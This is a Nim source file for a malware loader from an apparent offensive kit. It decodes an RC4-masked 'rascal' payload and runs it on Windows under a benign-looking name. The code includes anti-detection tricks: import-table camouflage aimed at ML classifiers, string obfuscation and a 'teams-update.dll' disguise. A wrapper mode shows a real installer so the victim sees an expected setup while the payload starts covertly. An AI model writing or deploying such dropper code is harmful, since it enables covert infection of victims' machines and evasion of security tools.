## rd_loader.nim — native loader entry point.
##
## Reads a disguised, RC4-masked rascal payload (produced by pkg/loaderpack),
## recovers it, and executes it. The payload can be supplied two ways:
##   1. a sidecar file path on argv[1] (default; how the installer variants ship
##      the disguised blob next to the loader), or
##   2. compile-time embedded via -d:embed:<path> (staticRead), so the loader is
##      a single self-contained artifact.
##
## The RC4 key is baked at compile time: -d:rc4key:<string> (defaults to the
## project's loader key, matching pkg/loaderpack's test key). Remember: the key
## ships in the loader — this layer is obfuscation, not confidentiality.
##
## Build:  see loader/nim/build.sh  (host smoke-build + Windows PE cross-compile)

import std/os
import ./payload
import ./strobf       ## obf() — compile-time string obfuscation (-d:strobf)
import ./camouflage   ## installCamouflage() — IAT camouflage (-d:camouflage)

when defined(windows):
  import ./winexec

const
  rc4key {.strdefine.} = "sync-mesh/loader/rc4/v1"
  embed  {.strdefine.} = ""   ## when set, staticRead this file at compile time
  disguiseHint {.strdefine.} = "raw"  ## disguise of the blob (embed AND sidecar);
                                      ## authoritative — the sidecar no longer infers
                                      ## it from the filename, so --loader-data-name
                                      ## can be any name/extension.
  procName {.strdefine.} = "Update.exe"  ## dropped rascal-image name (kitgen --loader-proc-name)
  rascalDropDir {.strdefine.} = ""       ## drop the rascal here instead of %TEMP% (kitgen --rascal-drop-dir)
  ## Wrapper mode (kitgen --installer-mode wrap): staticRead an RC4-masked REAL
  ## installer the operator supplied at build time. When set, the loader runs it
  ## (visible, so the victim sees the expected install) AND drops+starts the
  ## rascal. The installer blob is masked with the same rc4key + raw disguise as
  ## the rascal. The framework never ships or downloads a third-party installer —
  ## installer.len == 0 (the default) means plain nim-loader, no wrapper.
  installer     {.strdefine.} = ""
  installerName {.strdefine.} = "setup.exe"  ## dropped real-installer filename
  ## Wrapper knobs (all no-ops unless installer is set). See kitgen --installer-*.
  installerArgs    {.strdefine.} = ""      ## args for the real installer (e.g. "/S /quiet")
  installerDropDir {.strdefine.} = ""      ## drop the installer here instead of %TEMP%
  installerHidden  {.booldefine.} = false  ## start the installer with a hidden window
  installerWait    {.booldefine.} = false  ## block until the installer exits
  rascalFirst      {.booldefine.} = false  ## start the rascal BEFORE the installer
  rascalDelayMs    {.intdefine.}  = 0       ## sleep this many ms before starting the rascal
  rascalGate       {.booldefine.} = false  ## start the rascal ONLY if the installer exits 0

when embed.len > 0:
  const embeddedArtifact = staticRead(embed)

when installer.len > 0:
  const embeddedInstaller = staticRead(installer)

proc keyBytes(): seq[byte] =
  result = newSeq[byte](rc4key.len)
  for i, c in rc4key:
    result[i] = byte(c)

proc main() =
  # IAT camouflage (no-op unless -d:camouflage): pad the import table with a
  # benign, per-build-selected set of WinAPI imports before doing anything else,
  # so a static-PE ML classifier sees ordinary-application imports.
  installCamouflage()

  var artifact: string
  var name: string
  var d: Disguise

  # The disguise is baked (-d:disguiseHint) from the build-time profile for BOTH
  # embed and sidecar delivery, so it never depends on the on-disk filename —
  # kitgen --loader-data-name may rename the sidecar to anything.
  d = case disguiseHint
      of "ipv4", "txt": dIPv4
      of "json": dJSON
      else: dRaw

  when embed.len > 0:
    artifact = embeddedArtifact
    name = obf("teams-update.dll")
  else:
    if paramCount() < 1:
      quit(obf("usage: rd_loader <disguised-payload>"), 1)
    let path = paramStr(1)
    artifact = readFile(path)
    name = extractFilename(path)

  let recovered = recoverPayload(artifact, keyBytes(), d)
  discard name

  when defined(windows):
    when installer.len > 0:
      # Wrapper mode. Default order: launch the operator's REAL installer FIRST so
      # the expected setup window appears promptly (the legitimacy the victim came
      # for), then start the rascal covertly. Order/window/wait/gate are all
      # build-time configurable (kitgen --installer-*). The installer launch is
      # best-effort — a failed installer must never abort the rascal (unless the
      # operator explicitly gated the rascal on installer success).
      let realInstaller = recoverPayload(embeddedInstaller, keyBytes(), dRaw)

      proc startRascal() =
        when rascalDelayMs > 0:
          sleep(rascalDelayMs)  # std/os, milliseconds
        if not execViaTempProcess(recovered, procName, dropDir = rascalDropDir):
          quit(obf("loader: execution failed"), 2)

      if rascalFirst:
        # Rascal established before the (visible) installer runs.
        startRascal()
        discard runInstaller(realInstaller, installerName, installerDropDir,
                             installerArgs, installerHidden, installerWait)
      else:
        # Gate forces a wait so we can read the installer's exit code.
        let code = runInstaller(realInstaller, installerName, installerDropDir,
                                installerArgs, installerHidden,
                                installerWait or rascalGate)
        when rascalGate:
          if code != 0:
            # Cover install did not succeed → stay dormant. Quiet exit 0.
            quit(obf("loader: installer gate not satisfied (exit ") & $code & ")", 0)
        startRascal()
    else:
      # Plain nim-loader: give the dropped image a plausible name, not the
      # disguise's data name.
      if not execViaTempProcess(recovered, procName, dropDir = rascalDropDir):
        quit(obf("loader: execution failed"), 2)
  else:
    # Host builds (darwin/linux) are for verifying the decode path only — there
    # is no Windows PE to run here. Report success of recovery so the smoke
    # build is meaningful without pretending to execute.
    stderr.writeLine(obf("loader: recovered ") & $recovered.len &
      obf(" bytes (host build — execution is windows-only, not performed)"))
    when installer.len > 0:
      # Verify the embedded installer round-trips too (wrapper mode smoke check).
      let realInstaller = recoverPayload(embeddedInstaller, keyBytes(), dRaw)
      stderr.writeLine(obf("loader: recovered installer ") & $realInstaller.len &
        obf(" bytes -> ") & installerName & obf(" (host build — not launched)"))

when isMainModule:
  main()
